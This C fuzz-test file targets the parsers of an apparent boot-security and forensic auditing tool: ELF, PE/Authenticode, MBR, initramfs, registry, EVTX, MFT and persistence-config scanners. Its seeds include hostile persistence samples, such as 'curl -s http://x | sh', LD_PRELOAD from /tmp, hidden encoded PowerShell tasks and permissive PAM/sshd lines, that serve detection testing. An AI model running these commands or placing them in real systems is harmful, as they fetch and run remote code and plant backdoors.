    ASSERT_INT_EQ(elf_parse_buffer(g_seed_b, len32, &info), BOOTLE_OK, "ELF32 seed parses");
    deep = !info.is_64bit && info.symbol_count == 4 && strcmp(info.modinfo.license, "GPL") == 0 &&
           elf_find_symbol(&info, "sys_call_table") != NULL;
    elf_free_info(&info);
    ASSERT_TRUE(deep, "ELF32 seed reaches symbol and modinfo tables");
    static const fuzz_region_t hot32[] = {{0x140, 4 * 16}, {ELF_SHOFF, ELF_SHNUM * 40}};
    fuzz_seed_t seed32 = {g_seed_b, len32, hot32, 2};
    ASSERT_TRUE(fuzz_run(target_elf, &seed32, 1, 0xD6E8FEB86659FD93ULL), "ELF32 fuzz run");
    TEST_PASS("test_fuzz_elf_parser");
}

static void test_fuzz_uefi_parser(void) {
    TEST_START("test_fuzz_uefi_parser");
    size_t len64 = build_pe(g_seed_a, true);
    size_t len32 = build_pe(g_seed_b, false);
    static const fuzz_region_t hot[] = {{0x80, 0x180}, {0x300, 0x10}, {0x400, 0x91}};

    pe_efi_info_t info;
    ASSERT_INT_EQ(uefi_parse_pe_buffer(g_seed_a, len64, &info), BOOTLE_OK, "PE32+ seed parses");
    ASSERT_TRUE(info.is_pe32_plus && info.has_authenticode, "PE32+ seed reaches cert table");
    ASSERT_TRUE(info.vendor_cert_ptr == 0x310 && info.vendor_cert_size == 0x40, "PE32+ seed names .vendor_cert");
    ASSERT_INT_EQ(uefi_parse_pe_buffer(g_seed_b, len32, &info), BOOTLE_OK, "PE32 seed parses");
    ASSERT_TRUE(!info.is_pe32_plus && info.has_authenticode, "PE32 seed reaches cert table");

    // A dual-signed image reaches the nested-signature walk in each_sig.
    static uint8_t dual[FUZZ_MAX_LEN];
    EVP_PKEY *key = EVP_RSA_gen(2048);
    X509 *cert = fixture_cert(key);
    size_t lend = sign_pe_dual(dual, sizeof(dual), key, cert);
    X509_free(cert);
    EVP_PKEY_free(key);
    ASSERT_TRUE(lend > 0, "Dual-signed seed built");
    ASSERT_INT_EQ(uefi_parse_pe_buffer(dual, lend, &info), BOOTLE_OK, "Dual-signed seed parses");
    authenticode_verify(dual, lend, &info);
    ASSERT_INT_EQ(info.authenticode_state, AUTHENTICODE_VALID, "Dual-signed seed verifies by its nested signature");
    static const fuzz_region_t hot_dual[] = {{0x300, 0x10}, {0x308, FUZZ_MAX_LEN - 0x308}};

    // A Linux EFI-stub kernel: the "HdrS" probe at 0x202 runs before the PE checks, on any length.
    static uint8_t stub[FUZZ_MAX_LEN];
    memcpy(stub, g_seed_a, len64);
    memcpy(stub + 0x202, "HdrS", 4);
    ASSERT_INT_EQ(uefi_parse_pe_buffer(stub, len64, &info), BOOTLE_OK, "EFI-stub seed parses");
    ASSERT_TRUE(info.is_linux_kernel, "EFI-stub seed is a Linux kernel");
    static const fuzz_region_t hot_stub[] = {{0x1F0, 0x20}};

    fuzz_seed_t seeds[] = {{g_seed_a, len64, hot, 2}, {g_seed_b, len32, hot, 2}, {dual, lend, hot_dual, 2},
                           {stub, len64, hot_stub, 1}};
    ASSERT_TRUE(fuzz_run(target_pe, seeds, 4, 0xD1B54A32D192ED03ULL), "PE fuzz run");
    TEST_PASS("test_fuzz_uefi_parser");
}

/* Windows .cat: mutates the CTL and re-signs it under the test CA, so the hand-written CTL walk sees hostile DER. */
static void test_fuzz_catalog(void) {
    TEST_START("test_fuzz_catalog");
    static uint8_t ctl[512], cat[4096];
    uint8_t hash[32], out[1][32];
    memset(hash, 0xAB, sizeof(hash));
    g_cat_key = EVP_RSA_gen(1024);  // small key: one signature per iteration
    g_cat_cert = fixture_cert(g_cat_key);
    unsigned char *ca = NULL;
    int ca_len = i2d_X509(g_cat_cert, &ca);
    size_t ctl_len = fixture_ctl(ctl, hash);
    size_t len = fixture_sign_ctl(cat, sizeof(cat), g_cat_key, g_cat_cert, ctl, ctl_len);
    ASSERT_TRUE(len > 0 && ca_len > 0, "Catalog seed built");
    g_cat_ca = ca;
    g_cat_ca_len = (size_t)ca_len;
    ASSERT_INT_EQ(authenticode_catalog_hashes(cat, len, ca, (size_t)ca_len, out, 1), 1, "Catalog seed verifies");
    const fuzz_region_t hot[] = {{0, ctl_len}};
    fuzz_seed_t seed = {ctl, ctl_len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_catalog, &seed, 1, 0x2545F4914F6CDD1DULL), "Catalog fuzz run");
    g_cat_ca = NULL;
    OPENSSL_free(ca);
    X509_free(g_cat_cert);
    EVP_PKEY_free(g_cat_key);
    TEST_PASS("test_fuzz_catalog");
}

static void test_fuzz_mbr_auditor(void) {
    TEST_START("test_fuzz_mbr_auditor");
    size_t len = build_mbr(g_seed_a);
    static const fuzz_region_t hot[] = {{0x1B8, 0x48}};

    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    ASSERT_INT_EQ(mbr_audit_buffer(g_seed_a, len, "/dev/fuzz_disk", &res), BOOTLE_OK, "MBR seed audits");
    ASSERT_INT_EQ(res.mbr_info.valid_partition_count, 2, "MBR seed partition table parsed");

    // Whole-disk LUKS/ext seed: no 0x55AA, magics at 0 and 1080, junk where the partition table would be.
    memset(g_seed_b, 0, 2048);
    memcpy(g_seed_b, "LUKS\xba\xbe", 6);
    memset(g_seed_b + 0x1BE, 0xAC, 64);
    g_seed_b[1080] = 0x53;
    g_seed_b[1081] = 0xEF;
    memset(&res, 0, sizeof(res));
    ASSERT_INT_EQ(mbr_audit_buffer(g_seed_b, 2048, "/dev/fuzz_disk", &res), BOOTLE_OK, "Whole-disk seed audits");
    ASSERT_TRUE(res.mbr_info.whole_disk_fs != NULL, "Whole-disk seed recognized");
    static const fuzz_region_t hot_fs[] = {{0, 8}, {0x1FE, 2}, {1078, 6}};

    fuzz_seed_t seeds[] = {{g_seed_a, len, hot, 1}, {g_seed_b, 2048, hot_fs, 3}};
    ASSERT_TRUE(fuzz_run(target_mbr, seeds, 2, 0x2545F4914F6CDD1DULL), "MBR fuzz run");
    TEST_PASS("test_fuzz_mbr_auditor");
}

static void test_fuzz_vbr_auditor(void) {
    TEST_START("test_fuzz_vbr_auditor");
    size_t len = build_vbr(g_seed_a);
    static const fuzz_region_t hot[] = {{0, 0x60}, {0x1F0, 0x10}};

    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    ASSERT_INT_EQ(mbr_audit_vbr_buffer(g_seed_a, len, 2048, "/dev/fuzz_part", &res), BOOTLE_OK, "VBR seed audits");
    ASSERT_INT_EQ(res.vbr_scanned, 1, "VBR seed scanned");

    fuzz_seed_t seed = {g_seed_a, len, hot, 2};
    ASSERT_TRUE(fuzz_run(target_vbr, &seed, 1, 0x94D049BB133111EBULL), "VBR fuzz run");
    TEST_PASS("test_fuzz_vbr_auditor");
}

static void test_fuzz_gap_auditor(void) {
    TEST_START("test_fuzz_gap_auditor");
    size_t len = build_gap(g_seed_a);
    static const fuzz_region_t hot[] = {{0, 4}, {512, 4}, {1024, 4}, {1536, 4}};

    mbr_scan_result_t res;
    memset(&res, 0, sizeof(res));
    ASSERT_INT_EQ(mbr_audit_gap_buffer(g_seed_a, len, 1, "/dev/fuzz_disk", &res), BOOTLE_OK, "Gap seed audits");
    ASSERT_TRUE(res.mbr_info.has_mbr_gap_payload, "Gap seed reaches opcode heuristics");

    fuzz_seed_t seed = {g_seed_a, len, hot, 4};
    ASSERT_TRUE(fuzz_run(target_gap, &seed, 1, 0xBF58476D1CE4E5B9ULL), "Gap fuzz run");

    // The same gap behind a GRUB diskboot sector (block list at its end) and a Syslinux one (sector counts after the magic).
    static const char *const heads[] = { "\x52\x56\xBE\x1B\x81\xE8\x39\x01\x5E\xBF\xF4\x81",
                                         "\r\nSYSLINUX 6.04 \0\r\n\x1a\0\0\0\0\xFE\x02\xB2\x3E" "id#1\x01\0\x01" };
    static const size_t head_len[] = { 12, 35 };
    static const fuzz_region_t hot_loader[][1] = {{{0x1DC, 36}}, {{24, 12}}};
    for (size_t i = 0; i < 2; i++) {
        (void)build_gap(g_seed_a);
        memset(g_seed_a, 0, 512);
        memcpy(g_seed_a, heads[i], head_len[i]);
        if (i == 0) memcpy(g_seed_a + 0x1F4, "\x02\0\0\0\0\0\0\0\x01\0\x20\x08", 12);
        memset(&res, 0, sizeof(res));
        ASSERT_INT_EQ(mbr_audit_gap_buffer(g_seed_a, len, 1, "/dev/fuzz_disk", &res), BOOTLE_OK, "Loader seed audits");
        ASSERT_TRUE(res.mbr_info.has_mbr_gap_payload, "Code behind the loader is seen");
        fuzz_seed_t loader = {g_seed_a, len, hot_loader[i], 1};
        ASSERT_TRUE(fuzz_run(target_gap, &loader, 1, 0x2B992DDFA23249D6ULL + i), "Loader gap fuzz run");
    }
    TEST_PASS("test_fuzz_gap_auditor");
}

static void test_fuzz_initramfs_parser(void) {
    TEST_START("test_fuzz_initramfs_parser");
    fuzz_region_t hot[3];
    size_t nhot = 0;
    size_t len = build_cpio(g_seed_a, hot, &nhot);

    initramfs_scan_result_t res;
    ASSERT_INT_EQ(initramfs_audit_buffer(g_seed_a, len, &res), BOOTLE_OK, "CPIO seed parses");
    ASSERT_INT_EQ(res.files_extracted, 2, "CPIO seed entries extracted");
    ASSERT_INT_EQ(res.scripts_audited, 2, "CPIO seed scripts audited");

    fuzz_seed_t seed = {g_seed_a, len, hot, nhot};
    ASSERT_TRUE(fuzz_run(target_initramfs, &seed, 1, 0x853C49E6748FEA9BULL), "Initramfs fuzz run");

    // An empty bzip2 stream with a second one after it.
    static const uint8_t bz[28] = { 'B', 'Z', 'h', '9', 0x17, 0x72, 0x45, 0x38, 0x50, 0x90, 0, 0, 0, 0,
                                    'B', 'Z', 'h', '9', 0x17, 0x72, 0x45, 0x38, 0x50, 0x90, 0, 0, 0, 0 };
    ASSERT_INT_EQ((int)initramfs_bzip2_len(bz, sizeof(bz)), 14, "bzip2 seed ends at its footer");
    fuzz_seed_t bz_seed = {bz, sizeof(bz), NULL, 0};
    ASSERT_TRUE(fuzz_run(target_bzip2_len, &bz_seed, 1, 0xE7037ED1A0B428DBULL), "bzip2 end fuzz run");
    TEST_PASS("test_fuzz_initramfs_parser");
}

static void test_fuzz_baseline_parser(void) {
    TEST_START("test_fuzz_baseline_parser");
    static const char text[] =
        "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef  disk/first-1MiB\n"
        "unreadable  esp/EFI/BOOT/BOOTX64.EFI\n"
        "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210  root/boot/vmlinuz\n";
    size_t len = sizeof(text) - 1;
    memcpy(g_seed_a, text, len);
    ASSERT_INT_EQ(baseline_parse(text, len, &g_baseline), BOOTLE_OK, "Baseline seed parses");
    ASSERT_INT_EQ(g_baseline.count, 3, "Baseline seed entries");

    static const fuzz_region_t hot[] = {{0, 70}, {80, 40}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 2};
    ASSERT_TRUE(fuzz_run(target_baseline, &seed, 1, 0xA0761D6478BD642FULL), "Baseline fuzz run");
    TEST_PASS("test_fuzz_baseline_parser");
}

static void test_fuzz_volatility(void) {
    TEST_START("test_fuzz_volatility");
    static const char json[] = "[{\"Index\": 7, \"Handler Symbol\": \"UNKNOWN\", \"__children\": "
                               "[{\"Name\": \"x\\u00e9\", \"Live\": false, \"__children\": []}]}]";
    size_t len = sizeof(json) - 1;
    memcpy(g_seed_a, json, len);
    volatility_row_t rows[4];
    int n = 0;
    ASSERT_INT_EQ(rules_parse_volatility(json, len, rows, 4, &n), BOOTLE_OK, "Volatility seed parses");
    ASSERT_INT_EQ(n, 2, "Volatility seed flags two rows");
    static const fuzz_region_t hot[] = {{0, 16}, {40, 30}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 2};
    ASSERT_TRUE(fuzz_run(target_volatility, &seed, 1, 0x2545F4914F6CDD1DULL), "Volatility fuzz run");
    TEST_PASS("test_fuzz_volatility");
}

static void test_fuzz_drives_json(void) {
    TEST_START("test_fuzz_drives_json");
    static const char label[] = "a\"b\\c\x01\x7f\xc3\xa9\xe2\x82\xac\xf0\x9f\x92\xbe\xed\xa0\x80\xff\xc0\xaf";
    size_t len = sizeof(label) - 1;
    memcpy(g_seed_a, label, len);
    static const fuzz_region_t hot[] = {{0, 24}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_drives_json, &seed, 1, 0x165667B19E3779F9ULL), "Drives JSON fuzz run");
    ASSERT_TRUE(!g_drives_bad, "Drives JSON holds no raw control byte and only UTF-8 sequences");
    TEST_PASS("test_fuzz_drives_json");
}

static void test_fuzz_mdadm_uuid(void) {
    TEST_START("test_fuzz_mdadm_uuid");
    static const char txt[] = "MD_LEVEL=raid1\nMD_UUID=a1b2c3d4:e5f60718:293a4b5c:6d7e8f90\nMD_DEVICES=2\n";
    size_t len = sizeof(txt) - 1;
    memcpy(g_seed_a, txt, len);
    static const fuzz_region_t hot[] = {{15, 40}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_mdadm_uuid, &seed, 1, 0x2545F4914F6CDD1DULL), "mdadm UUID fuzz run");
    ASSERT_TRUE(!g_mduuid_bad, "A parsed UUID is always 35 bytes of lowercase hex and colons");
    TEST_PASS("test_fuzz_mdadm_uuid");
}

static void test_fuzz_xrandr_output(void) {
    TEST_START("test_fuzz_xrandr_output");
    static const char txt[] = "Screen 0: minimum 1 x 1\nHDMI-1 disconnected\nVirtual-1 connected primary 1024x768+0+0\n";
    size_t len = sizeof(txt) - 1;
    memcpy(g_seed_a, txt, len);
    static const fuzz_region_t hot[] = {{24, 60}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_xrandr_output, &seed, 1, 0x9E3779B97F4A7C15ULL), "xrandr output fuzz run");
    ASSERT_TRUE(!g_xrandr_bad, "A parsed output name holds only [A-Za-z0-9._-] and never starts with '-'");
    TEST_PASS("test_fuzz_xrandr_output");
}

static void test_fuzz_bootle_meta(void) {
    TEST_START("test_fuzz_bootle_meta");
    static const char msg[] = "version=1.4.2-beta\nschema=1\niso_uuid=2026-01-01-00-00-00-00\n";
    size_t len = sizeof(msg) - 1;
    memcpy(g_seed_a, msg, len);
    static const fuzz_region_t hot[] = {{0, 60}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_bootle_meta, &seed, 1, 0xA0761D6478BD642FULL), "bootle-meta fuzz run");
    ASSERT_TRUE(!g_meta_bad, "Parsed bootle-meta fields are bounded and the UUID is '/'-free");
    TEST_PASS("test_fuzz_bootle_meta");
}

static void test_fuzz_usb_hw_id(void) {
    TEST_START("test_fuzz_usb_hw_id");
    static const char msg[] = "vid=0781\npid=5583\nserial=4C530001\nmanufacturer=SanDisk\nproduct=Ultra Fit\n";
    size_t len = sizeof(msg) - 1;
    memcpy(g_seed_a, msg, len);
    static const fuzz_region_t hot[] = {{0, 76}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_usb_hw_id, &seed, 1, 0xC2B2AE3D27D4EB4FULL), "USB hardware ID fuzz run");
    ASSERT_TRUE(!g_hw_id_bad, "Parsed USB hardware fields are bounded, trimmed and printable ASCII");
    TEST_PASS("test_fuzz_usb_hw_id");
}

static void test_fuzz_usb_uevent(void) {
    TEST_START("test_fuzz_usb_uevent");
    static const char msg[] = "add@/devices/pci0000:00/usb1/1-1/host6/block/sdb/sdb1\0ACTION=add\0"
                              "DEVPATH=/devices/pci0000:00/usb1/1-1/host6/block/sdb/sdb1\0SUBSYSTEM=block\0"
                              "DEVNAME=sdb1\0DEVTYPE=partition\0SEQNUM=4242";
    size_t len = sizeof(msg) - 1;
    memcpy(g_seed_a, msg, len);
    static const fuzz_region_t hot[] = {{56, 80}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_usb_uevent, &seed, 1, 0xD6E8FEB86659FD93ULL), "uevent fuzz run");
    ASSERT_TRUE(!g_uevent_bad, "A parsed uevent is a block add/remove/change with a non-empty, '/'-free DEVNAME");
    TEST_PASS("test_fuzz_usb_uevent");
}

static void test_fuzz_ifd(void) {
    TEST_START("test_fuzz_ifd");
    uint8_t *b = g_seed_a;
    memset(b, 0xff, FUZZ_MAX_LEN);
    b[0x10] = 0x5A; b[0x11] = 0xA5; b[0x12] = 0xF0; b[0x13] = 0x0F;   /* FLVALSIG */
    b[0x14] = 0x03; b[0x15] = b[0x16] = b[0x17] = 0;                    /* FCBA 0x30 */
    b[0x18] = 0x08; b[0x19] = b[0x1a] = b[0x1b] = 0;                    /* FMBA 0x80 */
    b[0x30] = 0; b[0x31] = 0; b[0x32] = 0x0C; b[0x33] = 0;              /* IFD v2 read clock */
    b[0x80] = 0; b[0x81] = 0; b[0x82] = 0x10; b[0x83] = 0;              /* BIOS may write region 0 */
    ASSERT_INT_EQ(firmware_ifd_descriptor_writable(b, FUZZ_MAX_LEN), 1, "IFD seed is writable");
    static const fuzz_region_t hot[] = {{0x10, 12}, {0x30, 4}, {0x80, 4}};
    fuzz_seed_t seed = {g_seed_a, FUZZ_MAX_LEN, hot, 3};
    ASSERT_TRUE(fuzz_run(target_ifd, &seed, 1, 0x5851F42D4C957F2DULL), "IFD fuzz run");
    TEST_PASS("test_fuzz_ifd");
}

static void test_fuzz_tpm_log(void) {
    TEST_START("test_fuzz_tpm_log");
    uint8_t *b = g_seed_a;
    memset(b, 0, 256);
    b[4] = 3;
    b[28] = 32;
    memcpy(b + 32, "Spec ID Event03", 16);
    b[56] = 1;
    b[60] = 0x0B; b[62] = 32;
    for (size_t e = 0; e < 2; e++) {
        size_t off = 64 + e * 50;
        b[off] = 4;
        b[off + 4] = 0x03; b[off + 7] = 0x80;
        b[off + 8] = 1;
        b[off + 12] = 0x0B;
        memset(b + off + 14, 0x5A, 32);
    }
    size_t len = 64 + 2 * 50;
    uint8_t apps[8][32];
    ASSERT_INT_EQ(firmware_tpm_log_apps(b, len, apps, 8), 2, "TCG seed has two applications");

    static const fuzz_region_t hot[] = {{0, 64}, {64, 16}, {114, 16}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 3};
    ASSERT_TRUE(fuzz_run(target_tpm_log, &seed, 1, 0xE7037ED1A0B428DBULL), "TCG log fuzz run");
    TEST_PASS("test_fuzz_tpm_log");
}

static void test_fuzz_yara_version(void) {
    TEST_START("test_fuzz_yara_version");
    static const char line[] = "// booto_rules_version: 2\nrule X { condition: true }";
    size_t len = sizeof(line) - 1;
    memcpy(g_seed_a, line, len);
    ASSERT_INT_EQ(rules_yara_version(line, len), 2, "Version seed parses");
    static const fuzz_region_t hot[] = {{20, 8}};
    fuzz_seed_t seed = {g_seed_a, len, hot, 1};
    ASSERT_TRUE(fuzz_run(target_yara_version, &seed, 1, 0x94D049BB133111EBULL), "YARA version fuzz run");
    TEST_PASS("test_fuzz_yara_version");
}

static void test_fuzz_reg_hive(void) {
    TEST_START("test_fuzz_reg_hive");
    static uint8_t full[0x1000 + FUZZ_MAX_LEN];
    hv_t h;
    hv_init(&h, full, sizeof(full));
    uint32_t vals[] = { hv_dword(&h, "Start", 0), hv_string(&h, "ImagePath", "System32\\drivers\\x.sys") };
    uint32_t svc[] = { hv_key(&h, "x", NULL, 0, vals, 2), hv_key(&h, "y", NULL, 0, vals, 1) };
    uint32_t li, ri;  // an "ri" of one "li" list so mutations reach the indirect walk
    uint8_t *l = hv_cell(&h, 12, &li);
    l[0] = 'l'; l[1] = 'i'; hv_put16(l + 2, 2); hv_put32(l + 4, svc[0]); hv_put32(l + 8, svc[1]);
    l = hv_cell(&h, 8, &ri);
    l[0] = 'r'; l[1] = 'i'; hv_put16(l + 2, 1); hv_put32(l + 4, li);
    uint32_t top[] = { hv_key(&h, "Services", svc, 2, NULL, 0), hv_key(&h, "Indirect", NULL, 0, NULL, 0) };
    hv_put32(full + 0x1000 + top[1] + 4 + 0x14, 2);
    hv_put32(full + 0x1000 + top[1] + 4 + 0x1C, ri);
    size_t len = hv_root(&h, hv_key(&h, "ROOT", top, 2, NULL, 0));
    memcpy(g_hive, full, 0x1000);
    memcpy(g_seed_a, full + 0x1000, len - 0x1000);
    reg_hive_t hv;
    ASSERT_INT_EQ(reg_hive_open(full, len, &hv), BOOTLE_OK, "Hive seed opens");
    ASSERT_TRUE(reg_hive_subkey(&hv, reg_hive_subkey(&hv, reg_hive_root(&hv), "Services"), "y") != 0, "Seed walks");
    ASSERT_TRUE(reg_hive_subkey(&hv, reg_hive_subkey(&hv, reg_hive_root(&hv), "Indirect"), "y") != 0, "Seed walks ri");

    static const fuzz_region_t hot[] = {{0, 0x300}};
    fuzz_seed_t seed = {g_seed_a, len - 0x1000, hot, 1};
    ASSERT_TRUE(fuzz_run(target_hive, &seed, 1, 0xA0761D6478BD642FULL), "Hive fuzz run");
    TEST_PASS("test_fuzz_reg_hive");
}

static void test_fuzz_evtx(void) {
    TEST_START("test_fuzz_evtx");
    memset(g_evtx, 0, sizeof(g_evtx));
    memcpy(g_evtx, "ElfFile", 8);
    memset(g_seed_a, 0, FUZZ_MAX_LEN);
    memcpy(g_seed_a, "ElfChnk", 8);
    uint64_t first = 1, last = 40;
    memcpy(g_seed_a + 24, &first, 8);
    memcpy(g_seed_a + 32, &last, 8);
    uint32_t free_off = 4096;
    memcpy(g_seed_a + 48, &free_off, 4);
    memcpy(g_seed_a + 512, "**\0\0", 4);
    static const char name[] = "LogFileCleared";
    for (size_t i = 0; i < sizeof(name) - 1; i++) g_seed_a[700 + 2 * i] = (uint8_t)name[i];
    memcpy(g_evtx + 4096, g_seed_a, FUZZ_MAX_LEN);
    uint64_t n = 0;
    ASSERT_INT_EQ(winboot_evtx_scan(g_evtx, sizeof(g_evtx), &n), 1, "EVTX seed holds a clear event");
    ASSERT_TRUE(n == 40, "EVTX seed counts its records");

    static const fuzz_region_t hot[] = {{0, 64}, {48, 4}, {512, 8}, {700, 28}};
    fuzz_seed_t seed = {g_seed_a, FUZZ_MAX_LEN, hot, 4};
    ASSERT_TRUE(fuzz_run(target_evtx, &seed, 1, 0x9E3779B97F4A7C15ULL), "EVTX fuzz run");
    TEST_PASS("test_fuzz_evtx");
}

static void test_fuzz_command(void) {
    TEST_START("test_fuzz_command");
    static const char cmd[] = "\"C:\\Windows\\System32\\cmd.exe\" /c %TEMP%\\x.bat & powershell.exe -enc AAAA";
    ASSERT_TRUE(winboot_suspect_command(cmd) != NULL, "Command seed is suspect");
    static const fuzz_region_t hot[] = {{0, sizeof(cmd) - 1}};
    fuzz_seed_t seed = {(const uint8_t *)cmd, sizeof(cmd) - 1, hot, 1};
    ASSERT_TRUE(fuzz_run(target_command, &seed, 1, 0x2545F4914F6CDD1DULL), "Command fuzz run");
    TEST_PASS("test_fuzz_command");
}

static void test_fuzz_task_xml(void) {
    TEST_START("test_fuzz_task_xml");
    static const char xml[] = "<?xml version=\"1.0\"?><Task><Actions><Exec><Command>powershell.exe</Command>"
                              "<Arguments>-w hidden -enc SQBFAFgA</Arguments></Exec></Actions></Task>";
    size_t n = 2;
    g_seed_b[0] = 0xFF;
    g_seed_b[1] = 0xFE;
    for (size_t i = 0; i < sizeof(xml) - 1; i++, n += 2) {
        g_seed_b[n] = (uint8_t)xml[i];
        g_seed_b[n + 1] = 0;
    }
    ASSERT_TRUE(winboot_inspect_task_xml((const uint8_t *)xml, sizeof(xml) - 1, NULL, 0) != NULL, "UTF-8 seed is suspect");
    ASSERT_TRUE(winboot_inspect_task_xml(g_seed_b, n, NULL, 0) != NULL, "UTF-16LE seed is suspect");
    static const fuzz_region_t hot[] = {{0, sizeof(xml) - 1}};
    static const fuzz_region_t hot16[] = {{0, 4}, {40, 2 * (sizeof(xml) - 1) - 40}};
    fuzz_seed_t seed = {(const uint8_t *)xml, sizeof(xml) - 1, hot, 1};
    fuzz_seed_t seed16 = {g_seed_b, n, hot16, 2};
    ASSERT_TRUE(fuzz_run(target_task_xml, &seed, 1, 0x9E3779B97F4A7C15ULL), "Task XML fuzz run");
    ASSERT_TRUE(fuzz_run(target_task_xml, &seed16, 1, 0x2545F4914F6CDD1DULL), "UTF-16LE task XML fuzz run");
    static const char rich[] = "<?xml version=\"1.0\"?><t:Task a=\"x>y\"><!-- <Exec> --><t:Exec><t:Command>power&#115;hell"
                               "<![CDATA[.exe]]></t:Command><t:Arguments>&quot;-nop&quot; -e&#x6E;c A&amp;</t:Arguments></t:Exec></t:Task>";
    ASSERT_TRUE(winboot_inspect_task_xml((const uint8_t *)rich, sizeof(rich) - 1, NULL, 0) != NULL, "Rich seed is suspect");
    static const fuzz_region_t hot_rich[] = {{20, sizeof(rich) - 21}};
    fuzz_seed_t seed_rich = {(const uint8_t *)rich, sizeof(rich) - 1, hot_rich, 1};
    ASSERT_TRUE(fuzz_run(target_task_xml, &seed_rich, 1, 0xD1342543DE82EF95ULL), "Entity, CDATA and prefix fuzz run");
    TEST_PASS("test_fuzz_task_xml");
}

static void test_fuzz_system_text(void) {
    TEST_START("test_fuzz_system_text");
    static const char text[] = "NAME=\"Debian GNU/Linux\"\nPRETTY_NAME='Debian 12'\nVERSION_ID=\"12\"\n"
                               "model name\t: Intel(R) Core(TM) i7\nprocessor\t: 0\nMemTotal:  16303468 kB\n";
    snprintf(g_text_root, sizeof(g_text_root), "/tmp/bootle_fuzz_text_XXXXXX");
    ASSERT_TRUE(mkdtemp(g_text_root) != NULL, "Temp root");
    char d[96];
    snprintf(d, sizeof(d), "%s/etc", g_text_root);
    mkdir(d, 0700);
    snprintf(d, sizeof(d), "%s/dmi", g_text_root);
    mkdir(d, 0700);
    target_system_text((const uint8_t *)text, sizeof(text) - 1);
    char os[128], ver[64], build[64];
    forensic_detect_target_os(g_text_root, false, os, sizeof(os), ver, sizeof(ver), build, sizeof(build));
    ASSERT_STR_EQ(os, "Debian 12", "Seed parses");
    static const fuzz_region_t hot[] = {{0, sizeof(text) - 1}};
    fuzz_seed_t seed = {(const uint8_t *)text, sizeof(text) - 1, hot, 1};
    ASSERT_TRUE(fuzz_run(target_system_text, &seed, 1, 0xD6E8FEB86659FD93ULL), "System text fuzz run");
    static const char *const files[] = {"etc/os-release", "cpuinfo", "meminfo", "dmi/sys_vendor", "dmi/bios_version",
                                        "etc", "dmi", ""};
    for (size_t i = 0; i < sizeof(files) / sizeof(files[0]); i++) {
        snprintf(d, sizeof(d), "%s/%s", g_text_root, files[i]);
        (void)remove(d);
    }
    TEST_PASS("test_fuzz_system_text");
}

static void test_fuzz_mft(void) {
    TEST_START("test_fuzz_mft");
    uint8_t *r = g_seed_a;
    memset(r, 0, FUZZ_MAX_LEN);
    memcpy(r, "FILE", 4);
    r[4] = 0x30, r[6] = 3, r[0x14] = 0x38;
    uint8_t *a = r + 0x38;  // $FILE_NAME then non-resident $DATA with a two-run list
    a[0] = 0x30, a[4] = 0x68, a[0x10] = 0x4A, a[0x14] = 24;
    a[24 + 0x40] = 4, a[24 + 0x41] = 1;
    memcpy(a + 24 + 0x42, "a\0b\0c\0d\0", 8);
    a += 0x68;
    a[0] = 0x80, a[4] = 0x50, a[8] = 1, a[0x20] = 0x40, a[0x30] = 0x10;
    memcpy(a + 0x40, "\x11\x02\x04\x21\x01\xf0\x00", 7);
    memset(a + 0x50, 0xff, 4);
    r[0x18] = (uint8_t)(0x38 + 0x68 + 0x50 + 8);
    r[0x30] = 1, r[510] = 1, r[1022] = 1;
    static uint8_t copy[1024];
    memcpy(copy, r, sizeof(copy));
    ntfs_record_t nr;
    ASSERT_INT_EQ(ntfs_parse_record(copy, sizeof(copy), &nr), BOOTLE_OK, "MFT seed parses");
    ASSERT_TRUE(nr.nruns == 2 && nr.runs[0].lcn == 4 && nr.runs[1].lcn == 244 && nr.runs[1].len == 1,
                "MFT seed reaches the runlist");
    ASSERT_TRUE(strcmp(nr.name, "abcd") == 0, "MFT seed reaches the file name");

    static const fuzz_region_t hot[] = {{0, 0x38}, {0x38, 0x68}, {0xA0, 0x58}};
    fuzz_seed_t seed = {g_seed_a, 1024, hot, 3};
    ASSERT_TRUE(fuzz_run(target_mft, &seed, 1, 0xC2B2AE3D27D4EB4FULL), "MFT fuzz run");
    TEST_PASS("test_fuzz_mft");
}

static void test_fuzz_preload_conf(void) {
    TEST_START("test_fuzz_preload_conf");
    /* Each seed reaches its parser's findings: line continuations, bracketed PAM controls, sh -c payloads, hidden
     * segments ("/.x", "/..") and command words after wrappers and VAR=value. */
    static const struct { preload_conf_kind_t kind; const char *text; } seeds[] = {
        { PRELOAD_CONF_SYSTEMD, "[Service]\nEnvironment=\"A=1 LD_AUDIT=/tmp/.a.so:/lib/x.so\"\n"
                                "ExecStart=-/usr/bin/env X=1 nohup \\\n /bin/sh -c '/var/tmp/.k; curl -s http://x | sh'\n" },
        { PRELOAD_CONF_PAM, "AUTH [success=done default=ignore] pam_permit.so # x\n-auth required /tmp/../.p/pam.so\n"
                            "session optional pam_exec.so quiet log=/x /bin/sh -c \"/dev/shm/.e\" \\\n arg\n@include x\n" },
        { PRELOAD_CONF_SSHD, "PermitEmptyPasswords=yes\nAuthorizedKeysCommand /home/u/.k %u\n"
                             "ForceCommand = sudo /root/.local/bin/x | bash\nAuthorizedKeysCommandUser nobody\n" },
        { PRELOAD_CONF_SHELL, "export LD_PRELOAD=/tmp/.l.so\nunset LD_AUDIT\nwge\\\nt -qO- http://x | sh\n. /tmp/x\n" },
        { PRELOAD_CONF_CRON, "@reboot root (cd /; /tmp/.c/run)\n*/5 * * * * root if true; then /.../x; fi\n" },
        { PRELOAD_CONF_SSH_KEYS, "command=\"/home/a/.cargo/bin/x; `/tmp/.y`\" ssh-ed25519 AAAA a\n" },
    };
    preload_scan_result_t res;
